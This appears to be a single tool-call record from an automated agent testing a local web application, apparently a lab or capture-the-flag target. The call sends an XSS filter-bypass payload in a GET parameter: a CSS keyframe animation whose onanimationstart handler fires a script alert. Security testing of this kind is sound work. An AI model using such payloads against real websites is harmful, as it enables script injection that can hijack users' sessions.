# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if \u003cstyle\u003e and \u003cdiv\u003e tags survive filter and CSS animation event auto-fires","directly_call_identifier":"css_animation_event_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cstyle\u003e@keyframes x{from{color:red}to{color:blue}}\u003c/style\u003e\u003cdiv style=\"animation-name:x\" onanimationstart=\"alert('XSS')\"\u003e\u003c/div\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

